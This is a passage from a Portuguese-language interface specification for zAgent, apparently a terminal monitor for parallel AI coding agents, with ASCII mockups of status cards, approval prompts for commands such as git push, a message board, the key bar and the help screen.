|  M README.md                                                  │ ↓ mais 2 abaixo                              |
| ~/dev/zagent $                                                │                                              |
|                                                               │                                              |
|                                                               │                                              |
|                                                               │                                              |
|                                                               │ a aprovar (2)  s parar  d diff       ? ajuda |
| zAgent  zagent ▸1 !1  site !1  api-pag… ▸1                                ! 2 aprovações: tecla a no monitor |
+--------------------------------------------------------------------------------------------------------------+
```

### 4.2 Cabeçalho

A primeira linha, com fundo `surface`. Da esquerda para a direita:

1. ` z ` em `accent` e negrito;
2. o nome do projeto, em `fg` e negrito; quando há mais de um projeto aberto, depois do nome vem a posição, como ` 1/3`, em `muted`;
3. os contadores dos estados que não são zero, nesta ordem: `▸ ◔ ◌ ◷ ↯ ✗ ✓`. Cada símbolo vem na cor do estado, seguido do número em `fg`;
4. o custo do projeto, como `US$ 0,37`, em `muted`;
5. à direita, o selo de aprovações: `! 2 aprovações` em `warn` e negrito; `!! 2 aprovações` em `catastrophic` e negrito quando ao menos uma pendente é catastrófica. O número é o total da fila global, de todos os projetos, porque `a` mostra todos. Sem aprovação pendente, o selo some.

Quando sobra espaço, os contadores usam a forma longa (`▸ 1 rodando  ✓ 2 prontos`). Quando falta espaço, o cabeçalho tira coisas nesta ordem:

1. o custo;
2. a forma longa do selo vira a curta (`! 2`, `!! 2`);
3. o nome do projeto encolhe até 6 colunas, com `…`;
4. contadores, nesta ordem: pronto, na fila, esperando, preparando. Rodando, interrompido e erro ficam sempre.

O selo de aprovações nunca sai. Sem conexão com o hub, o selo dá lugar a `sem conexão` (`error`) ou `reconectando…` (`warn`).

```text
+-- 60 colunas ----------------------------------------------+
| z  zagent 1/3  ▸1 ◔1 ◌1 ◷1 ↯1 ✗1 ✓1         ! 2 aprovações |
| z  site 2/3  ▸1 ✓2  US$ 0,52                 ! 1 aprovação |
| z  zagent  ▸1 ✓1  US$ 0,33                                 |
| z  zagent 1/3  ▸1 ✗1                           sem conexão |
+------------------------------------------------------------+
```

```text
+-- 110 colunas -----------------------------------------------------------------------------------------------+
| z  zagent 1/3  ▸1 ◔1 ◌1 ◷1 ↯1 ✗1 ✓1  US$ 0,37                                                 ! 2 aprovações |
| z  site 2/3  ▸ 1 rodando  ✓ 2 prontos  US$ 0,52                                                ! 1 aprovação |
| z  zagent  ▸ 1 rodando  ✓ 1 pronto  US$ 0,33                                                                 |
| z  api-pagamentos 3/3  ▸ 2 rodando  ↯ 1 interrompido                                          !! 1 aprovação |
+--------------------------------------------------------------------------------------------------------------+
```

### 4.3 Cards

**Card compacto** (painel com menos de 72 colunas):

- cabeça: `❯` (só no escolhido), símbolo, nome, rótulo do estado e tempo; à direita, os selos;
- até 2 linhas de ações, no formato `  │ <etiqueta> <texto>`, com a etiqueta alinhada à direita em 6 colunas;
- rodapé: `  │ <texto>` e, à direita, a contagem (`7 ações  1,2k tok`) ou o custo, quando cabem.

**Card largo** (72 colunas ou mais): a cabeça tem colunas fixas (nome com 12, rótulo com 12, tempo com 5, depois agente e modelo). À direita vêm ações, tokens, custo e selos. O rodapé mostra a branch à direita.

Cores: símbolo e rótulo na cor do estado; nome em `fg` e negrito; tempo, etiquetas, `│` e rodapé em `muted`; texto das ações em `fg`. A ação `erro` tem o texto em `error`, e a ação `pedido` tem o texto em `warn`. A cabeça do card escolhido tem fundo `selection` e o `❯` em `accent`.

| Estado | Símbolo | ASCII | Rótulo | Papel | Rodapé | Teclas do card |
|---|---|---|---|---|---|---|
| rodando | `▸` | `*` | RODANDO | `running` | `agora: <última ação>` | `s` `d` `enter` |
| preparando | `◔` | `+` | PREPARANDO | `preparing` | `Criando o worktree…` | `s` (cancela) |
| na fila | `◌` | `.` | NA FILA | `queued` | `1º na fila. Até 4 por vez, todas as abas.` | `s` (cancela) |
| esperando | `◷` | `:` | ESPERANDO | `waiting` | `Espera terminar: api, migra.` | `s` (cancela) |
| interrompido | `↯` | `/` | INTERROMPIDO | `interrupted` | `Parou quando o zAgent fechou. r retoma.` | `r` `x` `d` `D` |
| pulado | `↷` | `-` | PULADO | `skipped` | `Pulado: docs terminou com erro.` | `x` `D` |
| parado | `▢` | `=` | PARADO | `stopped` | `Parado por você. m manda nova instrução.` | `m` `d` `M` `x` `D` |
| erro | `✗` | `x` | ERRO | `error` | `Saiu com código 1.` | `m` `d` `x` `D` |
| pronto | `✓` | `v` | PRONTO | `done` | `+42 -7 em 3 arquivos` | `d` `M` `m` `x` `D` |

Dois casos especiais de RODANDO:

- com aprovação pendente: selo `! aprovar` e rodapé `! Esperando você aprovar. Tecle a.`, os dois em `warn`;
- com o revisor de comandos decidindo: rodapé `Revisor de comandos analisando o pedido…`, em `muted`.

Selos, em ordem de prioridade (no card compacto, entra o que couber):

| Selo | Papel | Quando |
|---|---|---|
| `! aprovar` | `warn` | o agente espera uma aprovação sua |
| `sem isolamento` | `warn` | o agente trabalha direto na pasta do projeto (projeto sem git ou isolamento desligado) |
| `juntado` | `ok` | a branch já foi juntada |
| `integração` | `accent` | é o revisor da integração criado por `i` |

A ordem dos cards é a de criação. Um card não muda de lugar quando muda de estado.

*Catálogo de estados, compacto (60 colunas).*

```text
+-- 60 colunas ----------------------------------------------+
|❯ ▸ api  RODANDO  2:14                                      |
|  │   Bash npm test -- --run src/api/routes.test.ts         |
|  │   Edit src/api/routes.ts                                |
|  │ agora: rodando os testes              7 ações  1,2k tok |
|                                                            |
|  ▸ api  RODANDO  2:51                            ! aprovar |
|  │   Bash npm run build                                    |
|  │ pedido git push origin zagent/api                       |
|  │ ! Esperando você aprovar. Tecle a.                      |
|                                                            |
|  ▸ api  RODANDO  2:49                                      |
|  │   Bash npm run build                                    |
|  │ pedido git push origin zagent/api                       |
|  │ Revisor de comandos analisando o pedido…                |
|                                                            |
|  ▸ ajuste  RODANDO  0:20                    sem isolamento |
|  │   Edit README.md                                        |
|  │ agora: editando o README                         1 ação |
|                                                            |
|  ◔ infra  PREPARANDO  0:04                                 |
|  │ Criando o worktree…                                     |
|                                                            |
|  ◌ migra  NA FILA                                          |
|  │ 1º na fila. Até 4 por vez, todas as abas.               |
|                                                            |
|  ◷ testes  ESPERANDO                                       |
|  │ Espera terminar: api, migra.                            |
|                                                            |
|  ↯ cache  INTERROMPIDO  3:05                               |
|  │   Edit src/cache.ts                                     |
|  │ Parou quando o zAgent fechou. r retoma.                 |
|                                                            |
|  ↷ deploy  PULADO                                          |
|  │ Pulado: docs terminou com erro.                         |
|                                                            |
|  ▢ relatorio  PARADO  1:12                                 |
|  │   Read docs/relatorio.md                                |
|  │ Parado por você. m manda nova instrução.                |
|                                                            |
|  ✗ docs  ERRO  0:52                                        |
|  │   Bash npm run lint                                     |
|  │   erro npm ERR! Missing script: "lint"                  |
|  │ Saiu com código 1.                             US$ 0,03 |
|                                                            |
|  ✓ front  PRONTO  6:40                                     |
|  │   Edit src/ui/Form.tsx                                  |
|  │    fim Formulário pronto; os testes passam.             |
|  │ +42 -7 em 3 arquivos                           US$ 0,21 |
|                                                            |
|  ✓ front  PRONTO  6:40                             juntado |
|  │    fim Formulário pronto; os testes passam.             |
|  │ Juntado em main (5d2e9a0). D apaga a branch.            |
|                                                            |
|  ▸ revisor  RODANDO  1:02                       integração |
|  │   Bash npm test                                         |
|  │ agora: testando a integração          4 ações  0,9k tok |
+------------------------------------------------------------+
```

*Catálogo de estados, largo (110 colunas).*

```text
+-- 110 colunas -----------------------------------------------------------------------------------------------+
|❯ ▸ api           RODANDO       2:14   Claude Code  sonnet                        7 ações  1,2k tok  US$ 0,12 |
|  │   Bash npm test -- --run src/api/routes.test.ts                                                           |
|  │   Edit src/api/routes.ts                                                                                  |
|  │ agora: rodando os testes                                                                       zagent/api |
|                                                                                                              |
|  ▸ api           RODANDO       2:51   Claude Code  sonnet             9 ações  1,6k tok  US$ 0,14  ! aprovar |
|  │   Bash npm run build                                                                                      |
|  │ pedido git push origin zagent/api                                                                         |
|  │ ! Esperando você aprovar este comando. Tecle a para ver.                                       zagent/api |
|                                                                                                              |
|  ◔ infra         PREPARANDO    0:04   Claude Code  sonnet                                                    |
|  │ Criando o worktree em .zagent/worktrees/infra…                                                            |
|                                                                                                              |
|  ◌ migra         NA FILA              Claude Code  sonnet                                                    |
|  │ 1º na fila. Rodam até 4 agentes por vez, somando todas as abas.                                           |
|                                                                                                              |
|  ◷ testes        ESPERANDO            Claude Code  sonnet                                                    |
|  │ Espera terminar: api, migra.                                                                              |
|                                                                                                              |
|  ↯ cache         INTERROMPIDO  3:05   OpenCode  gpt-5                                                        |
|  │   Edit src/cache.ts                                                                                       |
|  │ Parou quando o zAgent fechou. r retoma, x arquiva.                                           zagent/cache |
|                                                                                                              |
|  ↷ deploy        PULADO               Claude Code  sonnet                                                    |
|  │ Pulado: docs terminou com erro.                                                                           |
|                                                                                                              |
|  ▢ relatorio     PARADO        1:12   Claude Code  sonnet                                                    |
|  │   Read docs/relatorio.md                                                                                  |
|  │ Parado por você. m manda nova instrução.                                                 zagent/relatorio |
|                                                                                                              |
|  ✗ docs          ERRO          0:52   Claude Code  sonnet                        4 ações  0,3k tok  US$ 0,03 |
|  │   Bash npm run lint                                                                                       |
|  │   erro npm ERR! Missing script: "lint"                                                                    |
|  │ Saiu com código 1: npm ERR! Missing script: "lint"                                            zagent/docs |
|                                                                                                              |
|  ✓ front         PRONTO        6:40   Claude Code  sonnet                       12 ações  3,4k tok  US$ 0,21 |
|  │   Edit src/ui/Form.tsx                                                                                    |
|  │    fim Formulário pronto; os testes passam.                                                               |
|  │ +42 -7 em 3 arquivos                                                                         zagent/front |
|                                                                                                              |
|  ✓ front         PRONTO        6:40   Claude Code  sonnet              12 ações  3,4k tok  US$ 0,21  juntado |
|  │    fim Formulário pronto; os testes passam.                                                               |
|  │ Juntado em main (5d2e9a0). D apaga a branch.                                                 zagent/front |
+--------------------------------------------------------------------------------------------------------------+
```

### 4.4 Lista, rolagem e sanfona

- O card escolhido aparece inteiro. Os outros mostram cabeça e rodapé (2 linhas). Se nem assim couber (pouca altura, teclado do celular aberto), os outros mostram só a cabeça (1 linha).
- Quando há cards fora da tela, a última linha da lista mostra `↓ mais N abaixo`, e a primeira mostra `↑ mais N acima`, em `muted`.
- Se há agentes interrompidos, a primeira linha da lista é o aviso `↯ 1 agente parou quando o zAgent fechou. r retoma.`, em `interrupted`. Abaixo de 50 colunas, o aviso encurta para `↯ 1 interrompido. r retoma.` Ele some quando não sobra nenhum interrompido.

*Janela Agentes, layout estreito (60 colunas).*

```text
+-- 60 colunas ----------------------------------------------+
| z  zagent 1/3  ▸1 ◔1 ◌1 ◷1 ↯1 ✗1 ✓1         ! 2 aprovações |
| ↯ 1 agente parou quando o zAgent fechou. r retoma.         |
|❯ ▸ api  RODANDO  2:51                            ! aprovar |
|  │   Bash npm run build                                    |
|  │ pedido git push origin zagent/api                       |
|  │ ! Esperando você aprovar. Tecle a.                      |
|  ◔ infra  PREPARANDO  0:04                                 |
|  │ Criando o worktree…                                     |
|  ◌ migra  NA FILA                                          |
|  │ 1º na fila. Até 4 por vez, todas as abas.               |
|  ◷ testes  ESPERANDO                                       |
|  │ Espera terminar: api, migra.                            |
|  ↯ cache  INTERROMPIDO  3:05                               |
|  │ Parou quando o zAgent fechou. r retoma.                 |
|  ✗ docs  ERRO  0:52                                        |
|  │ Saiu com código 1: npm ERR! Missing script…    US$ 0,03 |
|  ✓ front  PRONTO  6:40                                     |
|  │ +42 -7 em 3 arquivos                           US$ 0,21 |
| ↓ mais 2 abaixo                                            |
| a aprovar (2)  s parar  d diff  enter abrir        ? ajuda |
+------------------------------------------------------------+
```

*Pouca altura: os outros cards em 1 linha (60 colunas).*

```text
+-- 60 colunas ----------------------------------------------+
| z  zagent 1/3  ▸1 ◔1 ◌1 ◷1 ↯1 ✗1 ✓1         ! 2 aprovações |
|❯ ▸ api  RODANDO  2:51                            ! aprovar |
|  │   Bash npm run build                                    |
|  │ pedido git push origin zagent/api                       |
|  │ ! Esperando você aprovar. Tecle a.                      |
|  ◔ infra  PREPARANDO  0:04                                 |
|  ◌ migra  NA FILA                                          |
|  ◷ testes  ESPERANDO                                       |
|  ↯ cache  INTERROMPIDO  3:05                               |
| ↓ mais 4 abaixo                                            |
|                                                            |
| a aprovar (2)  s parar  d diff                     ? ajuda |
+------------------------------------------------------------+
```

*Monitor sozinho com 110 colunas (110 colunas).*

```text
+-- 110 colunas -----------------------------------------------------------------------------------------------+
| z  zagent 1/3  ▸1 ◔1 ◌1 ◷1 ↯1 ✗1 ✓1  US$ 0,37                                                 ! 2 aprovações |
| ↯ 1 agente parou quando o zAgent fechou. Selecione e tecle r para retomar.                                   |
|❯ ▸ api           RODANDO       2:51   Claude Code  sonnet             9 ações  1,6k tok  US$ 0,14  ! aprovar |
|  │   Bash npm run build                                                                                      |
|  │ pedido git push origin zagent/api                                                                         |
|  │ ! Esperando você aprovar este comando. Tecle a para ver.                                       zagent/api |
|  ◔ infra         PREPARANDO    0:04   Claude Code  sonnet                                                    |
|  │ Criando o worktree…                                                                                       |
|  ◌ migra         NA FILA              Claude Code  sonnet                                                    |
|  │ 1º na fila. Rodam até 4 agentes por vez, somando todas as abas.                                           |
|  ◷ testes        ESPERANDO            Claude Code  sonnet                                                    |
|  │ Espera terminar: api, migra.                                                                              |
|  ↯ cache         INTERROMPIDO  3:05   OpenCode  gpt-5                                                        |
|  │   Edit src/cache.ts                                                                                       |
|  │ Parou quando o zAgent fechou. r retoma.                                                      zagent/cache |
|  ✗ docs          ERRO          0:52   Claude Code  sonnet                        4 ações  0,3k tok  US$ 0,03 |
|  │   Bash npm run lint                                                                                       |
|  │   erro npm ERR! Missing script: "lint"                                                                    |
|  │ Saiu com código 1: npm ERR! Missing script: "lint"                                            zagent/docs |
|  ✓ front         PRONTO        6:40   Claude Code  sonnet                       12 ações  3,4k tok  US$ 0,21 |
|  │   Edit src/ui/Form.tsx                                                                                    |
|  │    fim Formulário pronto; os testes passam.                                                               |
|  │ +42 -7 em 3 arquivos                                                                         zagent/front |
|                                                                                                              |
|                                                                                                              |
| a aprovar (2)  s parar  d diff  enter abrir  n novo  b quadro  o projetos  , config  q sair          ? ajuda |
+--------------------------------------------------------------------------------------------------------------+
```

### 4.5 Detalhe (`enter`)

`enter` abre o detalhe do card escolhido no painel do monitor; `enter` ou `esc` fecham. O detalhe mostra a cabeça do card e depois:

- `agente`: nome, versão e modelo;
- `guarda`: a política de comandos em uso;
- `branch`: a branch e de onde saiu (`zagent/api, saiu de main (3f9e1c2)`);
- `pasta`: o worktree;
- `tarefa`: o texto inteiro, quebrado na largura;
- uma linha `─` e todas as ações, com rolagem (`↑ ↓`, `PgUp` `PgDn`, `g` `G`).

As teclas do card continuam valendo no detalhe.

```text
+-- 60 colunas ----------------------------------------------+
| z  zagent 1/3  ▸1 ◔1 ◌1 ◷1 ↯1 ✗1 ✓1         ! 2 aprovações |
|❯ ▸ api  RODANDO  2:14                                      |
|  agente  Claude Code 2.1.335, modelo sonnet                |
|  guarda  Revisão por agente                                |
|  branch  zagent/api, saiu de main (3f9e1c2)                |
|  pasta   .zagent/worktrees/api                             |
|  tarefa  Criar a rota POST /pagamentos com validação e     |
|          testes. Não mexer no front.                       |
|  ────────────────────────────────────────────────────────  |
|  │   Read src/api/routes.ts                                |
|  │   Bash npm test -- --run src/api                        |
|  │   erro 2 testes falharam: routes.test.ts:41 e :77       |
|  │   Edit src/api/routes.ts                                |
|  │   Bash npm test -- --run src/api                        |
|  │ agora: rodando os testes               9 ações  1,6k tok|
|                                                            |
| ↑↓ rolar  s parar  d diff  esc voltar              ? ajuda |
+------------------------------------------------------------+
```

```text
+-- 110 colunas -----------------------------------------------------------------------------------------------+
| z  zagent 1/3  ▸1 ◔1 ◌1 ◷1 ↯1 ✗1 ✓1  US$ 0,37                                                 ! 2 aprovações |
|❯ ▸ api           RODANDO       2:14   Claude Code  sonnet                        9 ações  1,6k tok  US$ 0,12 |
|  agente  Claude Code 2.1.335, modelo sonnet           branch  zagent/api, saiu de main (3f9e1c2)             |
|  guarda  Revisão por agente                            pasta   .zagent/worktrees/api                         |
|  tarefa  Criar a rota POST /pagamentos com validação e testes. Não mexer no front.                           |
|  ──────────────────────────────────────────────────────────────────────────────────────────────────────────  |
|  │   Read src/api/routes.ts                                                                                  |
|  │   Bash npm test -- --run src/api                                                                          |
|  │   erro 2 testes falharam: test/routes.test.ts:41 (esperava 422, veio 500) e :77                           |
|  │   Edit src/api/routes.ts                                                                                  |
|  │    msg ← front: Qual o formato do erro 422?                                                               |
|  │   Bash npm test -- --run src/api                                                                          |
|  │ agora: rodando os testes                                                                        zagent/api|
|                                                                                                              |
| ↑↓ rolar  s parar  d diff  b quadro  esc voltar                                                      ? ajuda |
+--------------------------------------------------------------------------------------------------------------+
```

### 4.6 Quadro (`b`)

O quadro mostra as mensagens que os agentes publicam (`board_post`) no projeto em foco: hora, `de → para` e o texto, quebrado com recuo. `principal` é o agente principal; `todos` é a mensagem para todos. O texto passa pelo `sanitize` padrão.

```text
+-- 60 colunas ----------------------------------------------+
| Quadro  zagent  4 mensagens                            ! 2 |
| 14:02  api → todos                                         |
|        Terminei a rota /pagamentos. O contrato está        |
|        em docs/api.md.                                     |
| 14:05  front → api                                         |
|        Qual o formato do erro 422?                         |
| 14:06  api → front                                         |
|        { "erro": string, "campos": string[] }              |
| 14:09  principal → todos                                   |
|        Não mexam no package.json; eu cuido dele.           |
|                                                            |
| ↑↓ rolar  g início  G fim  esc voltar              ? ajuda |
+------------------------------------------------------------+
```

```text
+-- 110 colunas -----------------------------------------------------------------------------------------------+
| Quadro  zagent  4 mensagens                                                                   ! 2 aprovações |
| 14:02  api → todos       Terminei a rota /pagamentos. O contrato está em docs/api.md.                        |
| 14:05  front → api       Qual o formato do erro 422?                                                         |
| 14:06  api → front       { "erro": string, "campos": string[] }                                              |
| 14:09  principal → todos Não mexam no package.json; eu cuido dele. Se precisarem de uma dependência nova,    |
|                          me avisem por aqui.                                                                 |
|                                                                                                              |
| ↑↓ rolar  PgUp PgDn página  g início  G fim  esc voltar                                              ? ajuda |
+--------------------------------------------------------------------------------------------------------------+
```

*Vazio, carregando e erro (60 colunas).*

```text
+-- 60 colunas ----------------------------------------------+
| Quadro  zagent                                             |
| Nenhuma mensagem no quadro.                                |
| Os agentes publicam avisos aqui com board_post.            |
|                                                            |
| esc voltar                                         ? ajuda |
|                                                            |
| Quadro  zagent                                             |
| Carregando o quadro…                                       |
| esc voltar                                         ? ajuda |
|                                                            |
| Quadro  zagent                                             |
| ✗ Não consegui ler o quadro: sem conexão com o hub.        |
| Tentando de novo…                                          |
| esc voltar                                         ? ajuda |
+------------------------------------------------------------+
```

*Vazio, carregando e erro (110 colunas).*

```text
+-- 110 colunas -----------------------------------------------------------------------------------------------+
| Quadro  zagent                                                                                               |
| Nenhuma mensagem no quadro. Os agentes publicam avisos aqui com board_post.                                  |
|                                                                                                              |
| esc voltar                                                                                           ? ajuda |
|                                                                                                              |
| Quadro  zagent                                                                                               |
| Carregando o quadro…                                                                                         |
| esc voltar                                                                                           ? ajuda |
|                                                                                                              |
| Quadro  zagent                                                                                               |
| ✗ Não consegui ler o quadro: sem conexão com o hub. Tentando de novo…                                        |
| esc voltar                                                                                           ? ajuda |
+--------------------------------------------------------------------------------------------------------------+
```

### 4.7 Barra de teclas

A última linha, com fundo `surface`. A tecla vem em `accent2` e a descrição em `fg`. `? ajuda` fica sempre à direita. As teclas mudam com o estado do card escolhido, e a barra mostra só o que cabe, nesta prioridade:

1. `a aprovar (N)`, quando há aprovação pendente;
2. as teclas do estado do card, na ordem da tabela da seção 4.3;
3. `enter abrir`, `n novo`, `b quadro`, `o projetos`, `, config`, `q sair`.

Uma mensagem curta (flash) substitui a barra por 3 segundos: `✓ Aprovado: git push origin zagent/api (api).` A antiga tecla `c` mostra o flash `A tecla c virou M: juntar com prévia.`

*Barras por estado (60 colunas).*

```text
+-- 60 colunas ----------------------------------------------+
| s parar  d diff  enter abrir  n novo               ? ajuda |
| a aprovar (2)  s parar  d diff  enter abrir        ? ajuda |
| s cancelar  enter abrir  n novo  b quadro          ? ajuda |
| d diff  M juntar  D apagar  m mensagem             ? ajuda |
| m mensagem  d diff  x arquivar  D apagar           ? ajuda |
| r retomar  x arquivar  D apagar  enter abrir       ? ajuda |
| m mensagem  x arquivar  D apagar  enter abrir      ? ajuda |
| n novo  o projetos  , config  q sair               ? ajuda |
| ✓ Aprovado: git push origin zagent/api (api).              |
+------------------------------------------------------------+
```

*Painel do layout largo (46 colunas).*

```text
+-- 46 colunas --------------------------------+
| a aprovar (2)  s parar  d diff       ? ajuda |
| d diff  M juntar  D apagar           ? ajuda |
| r retomar  x arquivar  D apagar      ? ajuda |
+----------------------------------------------+
```

```text
+-- 110 colunas -----------------------------------------------------------------------------------------------+
| a aprovar (2)  s parar  d diff  enter abrir  n novo  b quadro  o projetos  , config  q sair          ? ajuda |
| d diff  M juntar  D apagar  m mensagem  x arquivar  n novo  b quadro  i integrar  C limpeza  q sair  ? ajuda |
+--------------------------------------------------------------------------------------------------------------+
```

### 4.8 Campos de texto (`m` e `n`)

O campo aparece logo acima da barra de teclas. A lista continua visível em cima.

- `m` (em pronto, erro e parado): `Mensagem para <nome> (continua a sessão):`. Em outros estados, `m` mostra o flash `m vale para agentes prontos, com erro ou parados.`
- `n`: primeiro o nome (`Novo agente (Claude Code, sonnet). Nome:`), depois a tarefa (`Tarefa de <nome>:`). O agente e o modelo vêm de `agents.defaultWorker` e `agents.models`.
- Regras do nome: letras minúsculas, números e `-`, até 24 caracteres (como o `slug()` do orquestrador). `todos` e `principal` são reservados. O nome não pode repetir o de outro agente do projeto. O erro aparece abaixo do campo, em `error`, e o campo continua aberto.
- Teclas: `enter` confirma; `esc` cancela; `backspace`; `Ctrl+U` limpa; `← →`, `Home` e `End` movem o cursor. Uma quebra de linha colada vira espaço. Texto maior que o campo rola para a esquerda, com `…` no começo.

```text
+-- 60 colunas ----------------------------------------------+
| z  zagent 1/3  ▸1 ◔1 ◌1 ◷1 ↯1 ✗1 ✓1         ! 2 aprovações |
|❯ ✓ front  PRONTO  6:40                                     |
|  │   Edit src/ui/Form.tsx                                  |
|  │    fim Formulário pronto; os testes passam.             |
|  │ +42 -7 em 3 arquivos                           US$ 0,21 |
|  ✗ docs  ERRO  0:52                                        |
|  │ Saiu com código 1.                             US$ 0,03 |
| Mensagem para front (continua a sessão):                   |
| > Use o formato de erro { erro, campos }._                 |
| enter enviar  esc cancelar  ctrl+u limpar          ? ajuda |
+------------------------------------------------------------+
```

```text
+-- 110 colunas -----------------------------------------------------------------------------------------------+
| z  zagent 1/3  ▸1 ◔1 ◌1 ◷1 ↯1 ✗1 ✓1  US$ 0,37                                                 ! 2 aprovações |
|❯ ✓ front         PRONTO        6:40   Claude Code  sonnet                       12 ações  3,4k tok  US$ 0,21 |
|  │ +42 -7 em 3 arquivos                                                                         zagent/front |
| Mensagem para front (continua a sessão de onde parou):                                                       |
| > Use o formato de erro { erro, campos } e rode os testes de novo._                                          |
|                                                                                                              |
| enter enviar  esc cancelar  ctrl+u limpar  ←→ mover  home end início e fim                           ? ajuda |
+--------------------------------------------------------------------------------------------------------------+
```

*Nome, tarefa e erro (60 colunas).*

```text
+-- 60 colunas ----------------------------------------------+
| z  zagent 1/3  ▸1 ◔1 ◌1 ◷1 ↯1 ✗1 ✓1         ! 2 aprovações |
| Novo agente (Claude Code, sonnet). Nome:                   |
| > relatorio_                                               |
| enter seguir  esc cancelar                         ? ajuda |
|                                                            |
| z  zagent 1/3  ▸1 ◔1 ◌1 ◷1 ↯1 ✗1 ✓1         ! 2 aprovações |
| Tarefa de relatorio:                                       |
| > Resumir o que mudou nesta semana em docs/sem…_           |
| enter criar  esc cancelar                          ? ajuda |
|                                                            |
| z  zagent 1/3  ▸1 ◔1 ◌1 ◷1 ↯1 ✗1 ✓1         ! 2 aprovações |
| Novo agente (Claude Code, sonnet). Nome:                   |
| > todos_                                                   |
| ✗ Nome reservado: escolha outro.                           |
| enter seguir  esc cancelar                         ? ajuda |
+------------------------------------------------------------+
```

### 4.9 Ajuda (`?`)

Lista todas as teclas do monitor em dois grupos (agente escolhido e monitor) e a legenda dos símbolos. Abre em tela cheia e rola com `↑ ↓`. `?` ou `esc` fecham. Em cada tela nova, `?` abre a ajuda daquela tela, com as teclas dela.

```text
+-- 60 colunas ----------------------------------------------+
| Ajuda  monitor                                         ! 2 |
| Agente escolhido                                           |
|   ↑↓ k j   escolher agente (tab também)                    |
|   enter    abrir ou fechar o detalhe                       |
|   s        parar (ou cancelar, se na fila)                 |
|   m        mandar mensagem (continua a sessão)             |
|   r        retomar agente interrompido                     |
|   x        arquivar o card                                 |
|   d        ver o diff                                      |
|   M        juntar na branch do projeto                     |
|   D        apagar worktree e branch                        |
| Monitor                                                    |
|   n        novo agente                                     |
|   a        aprovações de comandos                          |
|   b        quadro de mensagens                             |
|   i        integrar os prontos numa branch nova            |
|   C        limpeza de worktrees e branches                 |
|   o        abrir projeto                                   |
|   [ ]      projeto anterior e próximo                      |
|   ,        configurações                                   |
|   q        sair do zAgent                                  |
| Símbolos                                                   |
|   ▸ rodando  ◔ preparando  ◌ na fila  ◷ esperando          |
|   ↯ interrompido  ↷ pulado  ▢ parado  ✗ erro  ✓ pronto     |
|                                                            |
|                                                            |
| ↑↓ rolar  esc fechar                                       |
+------------------------------------------------------------+
```

```text
+-- 110 colunas -----------------------------------------------------------------------------------------------+
| Ajuda  monitor                                                                                ! 2 aprovações |
| Agente escolhido                                    Monitor                                                  |
|   ↑↓ k j   escolher agente (tab também)               n        novo agente                                   |
|   enter    abrir ou fechar o detalhe                  a        aprovações de comandos                        |
|   s        parar (ou cancelar, se na fila)            b        quadro de mensagens                           |
|   m        mandar mensagem (continua a sessão)        i        integrar os prontos numa branch nova          |
|   r        retomar agente interrompido                C        limpeza de worktrees e branches               |
|   x        arquivar o card                            o        abrir projeto                                 |
|   d        ver o diff                                 [ ]      projeto anterior e próximo                    |
|   M        juntar na branch do projeto                ,        configurações                                 |
|   D        apagar worktree e branch                   q        sair do zAgent                                |
|                                                                                                              |
| ▸ rodando  ◔ preparando  ◌ na fila  ◷ esperando  ↯ interrompido  ↷ pulado  ▢ parado  ✗ erro  ✓ pronto        |
| Em qualquer tela: ? ajuda, a aprovações, esc ou q voltam, ctrl+c pede para sair.                             |
|                                                                                                              |
| esc fechar                                                                                                   |
+--------------------------------------------------------------------------------------------------------------+
```

### 4.10 Estados do monitor

- **Vazio:** `Nenhum agente neste projeto ainda.` e como começar.
- **Carregando:** `Conectando ao hub…`.
- **Erro:** o hub parou. O texto diz que os agentes pararam, onde está o histórico e o que fazer.
- **Reconectando:** o monitor mostra o último estado recebido, com `reconectando…` no cabeçalho.

```text
+-- 60 colunas ----------------------------------------------+
| z  zagent                                                  |
|                                                            |
| Nenhum agente neste projeto ainda.                         |
| Peça ao agente principal, na aba zagent, ou tecle n        |
| para criar um agente.                                      |
| n novo  o projetos  , config  q sair               ? ajuda |
|                                                            |
| z  zagent                                                  |
| Conectando ao hub…                                         |
| q sair                                             ? ajuda |
|                                                            |
| z  zagent                                      sem conexão |
| ✗ O hub do zAgent parou.                                   |
| Os agentes pararam junto. O histórico está salvo em        |
| .zagent/state/. Feche e abra o zAgent de novo: os          |
| agentes aparecem como interrompidos (r retoma).            |
|                                                            |
| q sair                                             ? ajuda |
|                                                            |
| z  zagent  ▸1 ✓1                             reconectando… |
|  ▸ api  RODANDO  2:14                                      |
| (mostrando o último estado recebido)                       |
| q sair                                             ? ajuda |
+------------------------------------------------------------+
```

```text
+-- 110 colunas -----------------------------------------------------------------------------------------------+
| z  zagent                                                                                                    |
|                                                                                                              |
| Nenhum agente neste projeto ainda. Peça ao agente principal, no painel ao lado, ou tecle n para criar um.    |
| n novo  o projetos  , config  q sair                                                                 ? ajuda |
|                                                                                                              |
| z  zagent                                                                                                    |
| Conectando ao hub…                                                                                           |
| q sair                                                                                               ? ajuda |
|                                                                                                              |
| z  zagent                                                                                        sem conexão |
| ✗ O hub do zAgent parou. Os agentes pararam junto; o histórico está salvo em .zagent/state/.                 |
| Feche e abra o zAgent de novo: os agentes aparecem como interrompidos (r retoma).                            |
| q sair                                                                                               ? ajuda |
+--------------------------------------------------------------------------------------------------------------+
```

### 4.11 Sair (`q`)

Se nada se perde (nenhum agente rodando e nenhuma aprovação pendente), `q` sai direto. Se algo se perde, a confirmação ocupa a parte de baixo do monitor e diz o quê. `Ctrl+C` mostra sempre essa confirmação. A confirmação é de nível 2 (seção 5.1): `s` sai e `n` ou `esc` ficam.

```text
+-- 60 colunas ----------------------------------------------+
| z  zagent 1/3  ▸1 ◔1 ◌1 ◷1 ↯1 ✗1 ✓1         ! 2 aprovações |
|❯ ▸ api  RODANDO  2:51                            ! aprovar |
|  │   Bash npm run build                                    |
|  │ pedido git push origin zagent/api                       |
|  │ ! Esperando você aprovar. Tecle a.                      |
|  ◔ infra  PREPARANDO  0:04                                 |
|  │ Criando o worktree…                                     |
|────────────────────────────────────────────────────────────|
| Sair do zAgent?                                            |
| 3 agentes trabalham em 2 projetos e 2 aprovações           |
| esperam você. Ao sair, os agentes param e as               |
| aprovações são recusadas. Na próxima vez, eles             |
| aparecem como interrompidos (r retoma).                    |
| Para sair sem parar nada: Ctrl+b d.                        |
|                                                            |
|                                                            |
| s sair  n ficar                                            |
+------------------------------------------------------------+
```

```text
+-- 110 colunas -----------------------------------------------------------------------------------------------+
| z  zagent 1/3  ▸1 ◔1 ◌1 ◷1 ↯1 ✗1 ✓1  US$ 0,37                                                 ! 2 aprovações |
|❯ ▸ api           RODANDO       2:51   Claude Code  sonnet             9 ações  1,6k tok  US$ 0,14  ! aprovar |
